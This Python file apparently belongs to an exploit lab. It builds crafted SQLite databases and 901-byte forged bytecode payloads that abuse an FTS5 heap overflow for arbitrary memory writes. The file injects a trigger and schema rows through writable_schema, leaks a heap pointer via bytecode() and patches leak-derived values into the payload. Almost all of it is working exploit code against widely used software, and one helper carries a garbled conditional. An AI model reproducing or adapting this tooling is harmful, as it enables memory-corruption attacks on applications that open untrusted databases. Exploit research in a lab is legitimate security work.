#!/usr/bin/env python3
"""gen_w80.py - payload / DB builders for write80-lab.

  - payload_ops(...) : build a 901-byte VdbeOp payload for the fce5d43893 bin-1024
    overflow with 1 pivot (OP_SetCookie P1=2, P2=301) + N contiguous dwords
    (OP_SetCookie P1=2, P2=0,1,2,...) + Halt.
  - build_static(db, ops): static mount (gen_pw.build; Vdbe resumes at pc=0 ->
    21 opcodes: 1 pivot + 18 dwords = 72 bytes).
  - build_dyn(src, db, placeholder_ops, patches, ...): dynamic mount (same
    structure as agents/arb-write/gen_dyn_fce5.py: trigger + vtabs in vacuum_db;
    the Vdbe resumes at pc=4 -> trampoline).  `patches` is a list of
    (payload_offset, sql_hex_expr): the 4 bytes at block offset 4+payload_offset
    are replaced in SQL by the 8 hex chars produced by sql_hex_expr (e.g. a P3
    field computed from the `bytecode()` leak).
  - check(payload): fts5PoslistFilterCallback framing emulation (mkprog).

All lab only (Linux x86_64, SQLite 3.54.0 base, simulated XZone, -no-pie).
Sources reused unmodified: agents/arb-write/{gen_pw.py,mkprog.py}.
"""
import os, sqlite3, sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, "..", ".."))
AW = os.path.join(REPO, "agents/arb-write")
if AW not in sys.path:
    sys.path.insert(0, AW)
import gen_pw, mkprog

OP = mkprog.op
PAY_ID = (42 << 37) + 116        # tx_data row of the 901-byte payload (gen_pw)
P2_PIVOT_LOW = 301                # low32 field of MemPage.aData (bin 1024)
P2_PIVOT_HI = 302                 # high32 field of MemPage.aData
PROG_SLOT = 8                     # dynamic mount: resume pc=4 -> Goto(8)
PROG_SLOT_LO = 0                  # alternative: pc=4 -> Goto(0) -> slots 0..2, slot3 Goto(8)


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def check(payload):
    return mkprog.check_framing(payload)


# ---------------------------------------------------------------------------
# payload layout helpers
# ---------------------------------------------------------------------------
def payload_static(target_low, values, pivot_p2=P2_PIVOT_LOW, trampoline='none',
                   pivot_p3=None, halt=True):
    """Static mount (pc=0) payload: pivot + len(values) SetCookie P2=0..N-1.

    On re-execution the Vdbe starts at pc=4 (seen in the dynamic mount) but in
    the static mount it starts at pc=0, so no trampoline is needed there.
    """
    if pivot_p3 is None:
        pivot_p3 = bswap32((target_low - 36) & 0xffffffff)
    ops = [OP('SetCookie', p1=2, p2=pivot_p2, p3=pivot_p3)]
    for i, v in enumerate(values):
        ops.append(OP('SetCookie', p1=2, p2=i, p3=bswap32(v)))
    if halt:
        ops.append(OP('Halt'))
    return mkprog.make_payload(ops)


def payload_tramp(target_low, values, mode='goto8', pivot_p2=P2_PIVOT_LOW,
                  pivot_p3=None, halt=True):
    """Payload for a Vdbe that resumes at pc=4 (dynamic mount).
      mode='goto8' : slots 0..7 = Goto(8); program at 8..17, Goto(18), 18..20
                     -> 13 executable ops max (1 pivot + 11 dwords + Halt).
      mode='goto0' : slots 0..2 = program, slot 3 = Goto(8), slots 4..7 = Goto(0),
                     slots 8..16 = program, slot 17 = Goto(18), 18..20 = program
                     -> 15 executable ops (1 pivot + 13 dwords + Halt).
    """
    if pivot_p3 is None:
        pivot_p3 = bswap32((target_low - 36) & 0xffffffff)
    pay = bytearray(901)

    def put(slot, ob):
        pay[slot * 40:slot * 40 + 40] = ob

    if mode == 'goto8':
        for s in range(8):
            put(s, OP('Goto', p2=PROG_SLOT))
        prog = [OP('SetCookie', p1=2, p2=pivot_p2, p3=pivot_p3)]
        for i, v in enumerate(values):
            prog.append(OP('SetCookie', p1=2, p2=i, p3=bswap32(v)))
        if halt:
            prog.append(OP('Halt'))
        slots = list(range(8, 17)) + [18, 19, 20]
        for k, ob in enumerate(prog):
            assert k < len(slots)
            put(slots[k], ob)
        put(17, OP('Goto', p2=18))
    elif mode == 'goto0':
        put(3, OP('Goto', p2=8))
        for s in range(4, 8):
            put(s, OP('Goto', p2=0))
        put(17, OP('Goto', p2=18))
        prog = [OP('SetCookie', p1=2, p2=pivot_p2, p3=pivot_p3)]
        for i, v in enumerate(values):
            prog.append(OP('SetCookie', p1=2, p2=i, p3=bswap32(v)))
        if halt:
            prog.append(OP('Halt'))
        slots = [0, 1, 2] + list(range(8, 17)) + [18, 19, 20]
        for k, ob in enumerate(prog):
            assert k < len(slots), ('too many ops', k)
            put(slots[k], ob)
    else:
        raise ValueError(mode)
    pay[864:888] = b'\x00' * 24      # apCsr[0..2] must stay 0
    return bytes(pay)


# ---------------------------------------------------------------------------
# static mount: gen_pw.build directly (VACUUM on this DB)
# ---------------------------------------------------------------------------
def build_static(db, payload, nrow=3, npos=1016):
    gen_pw.build(db, payload, 42, npos, None)
    return db


# ---------------------------------------------------------------------------
# dynamic mount: copy of gen_dyn_fce5.build with arbitrary SQL patches
# ---------------------------------------------------------------------------
def build_dyn(src, out, patches, nrow=2, pagesize=1024):
    """patches: list of (payload_offset, sql_hex_expr) -- 4 bytes each."""
    import sys as _sys
    if os.path.exists(out):
        os.remove(out)
    con = sqlite3.connect(out)
    con.execute("PRAGMA page_size=%d" % pagesize)
    con.execute("ATTACH '%s' AS s" % src)
    for (name, cols, suffix) in [
        ("p_tx_data", "id INTEGER PRIMARY KEY, block BLOB", ""),
        ("p_tx_idx", "segid, term, pgno, PRIMARY KEY(segid, term)", " WITHOUT ROWID"),
        ("p_tx_docsize", "id INTEGER PRIMARY KEY, sz BLOB", ""),
        ("p_tx_config", "k PRIMARY KEY, v", " WITHOUT ROWID"),
        ("p_tx_content", "id INTEGER PRIMARY KEY, c0, c1", ""),
        ("p_ty_data", "id INTEGER PRIMARY KEY, block BLOB", ""),
        ("p_ty_idx", "segid, term, pgno, PRIMARY KEY(segid, term)", " WITHOUT ROWID"),
        ("p_ty_docsize", "id INTEGER PRIMARY KEY, sz BLOB", ""),
        ("p_ty_config", "k PRIMARY KEY, v", " WITHOUT ROWID"),
    ]:
        tbl = name[2:]
        con.execute("CREATE TABLE %s(%s)%s" % (name, cols, suffix))
        con.execute("INSERT INTO %s SELECT * FROM s.%s" % (name, tbl))
    con.commit()
    con.execute("DETACH s")
    con.execute("CREATE VIRTUAL TABLE ft USING fts5(a)")
    con.execute("INSERT INTO ft(a) VALUES('hello world')")
    con.execute("CREATE TABLE n(x)")
    con.executemany("INSERT INTO n VALUES(?)", [(i,) for i in range(nrow)])
    con.execute("CREATE TABLE go(x)")
    con.execute("INSERT INTO go VALUES(1)")
    for v in ["CREATE VIEW pwn AS SELECT 'decoy' AS z WHERE 0",
              "CREATE VIEW lp AS SELECT 'decoy' AS v WHERE 0",
              "CREATE VIEW ptxdyn AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0",
              "CREATE VIEW tx_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0",
              "CREATE VIEW tx_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0",
              "CREATE VIEW tx_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0",
              "CREATE VIEW tx_config AS SELECT 1 AS k, 2 AS v WHERE 0",
              "CREATE VIEW tx_content AS SELECT 1 AS id, 2 AS c0, 3 AS c1 WHERE 0",
              "CREATE VIEW ty_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0",
              "CREATE VIEW ty_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0",
              "CREATE VIEW ty_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0",
              "CREATE VIEW ty_config AS SELECT 1 AS k, 2 AS v WHERE 0"]:
        con.execute(v)
    con.commit()
    con.close()

    # --- pass 1: lp (leak text) and ptxdyn (dynamic payload page) ---------
    lp_sql = ("CREATE TABLE IF NOT EXISTS lp AS SELECT p4 AS v FROM "
              "bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'")
    # block = 4-byte BE size + 901-byte payload ; patch at block offset 4+off
    # block = 4-byte BE size + 901-byte payload.  patch at payload offset o
    # = block[4+o..7+o] (0-based) = 1-based positions 5+o..8+o ; prefix length
    # (1-based) = 4+o, suffix starts at 1-based 9+o.
    ps = sorted([(4 + off, expr) for (off, expr) in patches])
    parts = []
    cur = 1
    for (b, expr) in ps:
        parts.append("hex(substr(block,%d,%d))" % (cur, b - cur + 1))
        parts.append(expr)
        cur = b + 5
    parts.append("hex(substr(block,%d))" % cur)
    ptxdyn_sql = (
        "CREATE TABLE IF NOT EXISTS ptxdyn AS WITH RECURSIVE "
        "leak(v) AS (SELECT p4 FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'), "
        "hexs(s) AS (SELECT upper(substr(v,6)) FROM leak WHERE v LIKE 'vtab:%'), "
        "c(i,n) AS (SELECT 1,0 UNION ALL SELECT i+1, n*16 + instr('0123456789ABCDEF', substr(hexs.s,i,1)) - 1 FROM c, hexs WHERE i <= length(hexs.s)), "
        "ptr(n) AS (SELECT n FROM c ORDER BY i DESC LIMIT 1) "
        "SELECT id, CASE WHEN id=__ID__ THEN unhex(__PARTS__) ELSE block END AS block FROM p_tx_data"
        .replace('__ID__', str(PAY_ID)).replace('__PARTS__', " || ".join(parts)))
    trig = ("CREATE TRIGGER tr AFTER INSERT ON go BEGIN "
            "INSERT INTO pwn SELECT 'leak:'||v FROM lp; "
            "DELETE FROM tx_data; INSERT INTO tx_data SELECT * FROM ptxdyn; "
            "DELETE FROM tx_idx; INSERT INTO tx_idx SELECT * FROM p_tx_idx; "
            "DELETE FROM tx_docsize; INSERT INTO tx_docsize SELECT * FROM p_tx_docsize; "
            "DELETE FROM tx_config; INSERT INTO tx_config SELECT * FROM p_tx_config; "
            "DELETE FROM tx_content; INSERT INTO tx_content SELECT * FROM p_tx_content; "
            "DELETE FROM ty_data; INSERT INTO ty_data SELECT * FROM p_ty_data; "
            "DELETE FROM ty_idx; INSERT INTO ty_idx SELECT * FROM p_ty_idx; "
            "DELETE FROM ty_docsize; INSERT INTO ty_docsize SELECT * FROM p_ty_docsize; "
            "DELETE FROM ty_config; INSERT INTO ty_config SELECT * FROM p_ty_config; "
            "INSERT INTO pwn SELECT count(*) FROM n CROSS JOIN ty('a*') AS y CROSS JOIN tx('c0 : a') AS x; "
            "END")
    con = sqlite3.connect(out)
    con.execute("PRAGMA writable_schema=ON")
    rows = [
        ('table', 'lp', 'lp', 3, lp_sql),
        ('table', 'ptxdyn', 'ptxdyn', 3, ptxdyn_sql),
        ('table', 'pwn', 'pwn', 3, 'CREATE TABLE IF NOT EXISTS pwn(z)'),
        ('index', 'txcreate', 'tx', 0, 'CREATE VIRTUAL TABLE tx USING fts5(c0, c1)'),
        ('index', 'tycreate', 'ty', 0, "CREATE VIRTUAL TABLE ty USING fts5(c0, content='')"),
        ('index', 'tr', 'go', 0, trig),
    ]
    for (typ, name, tbl, root, sql) in rows:
        con.execute("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES(?,?,?,?,?)",
                    (typ, name, tbl, root, sql))
    con.commit()
    con.execute("PRAGMA writable_schema=RESET")
    con.commit()
    con.close()
    return out


# SQL expressions for dynamic values (8 uppercase hex chars, big-endian = the
# 4 bytes written), computed from the runtime leak `ptr.n`:
def expr_const(v):
    return "'%08X'" % (v & 0xffffffff)


def expr_leak_add(k):
    """hex of (low32(leak) + k) -- dynamic 32-bit value."""
    return "printf('%%08X', (((SELECT n FROM ptr) & 4294967295) + %d) & 4294967295)" % k


def expr_leak_xor(v):
    return "printf('%%08X', ((((SELECT n FROM ptr) & 4294967295) %d) & 4294967295))" % 0 if False else \
           "printf('%%08X', ((((SELECT n FROM ptr) & 4294967295) ^ %d) & 4294967295))" % (v & 0xffffffff)
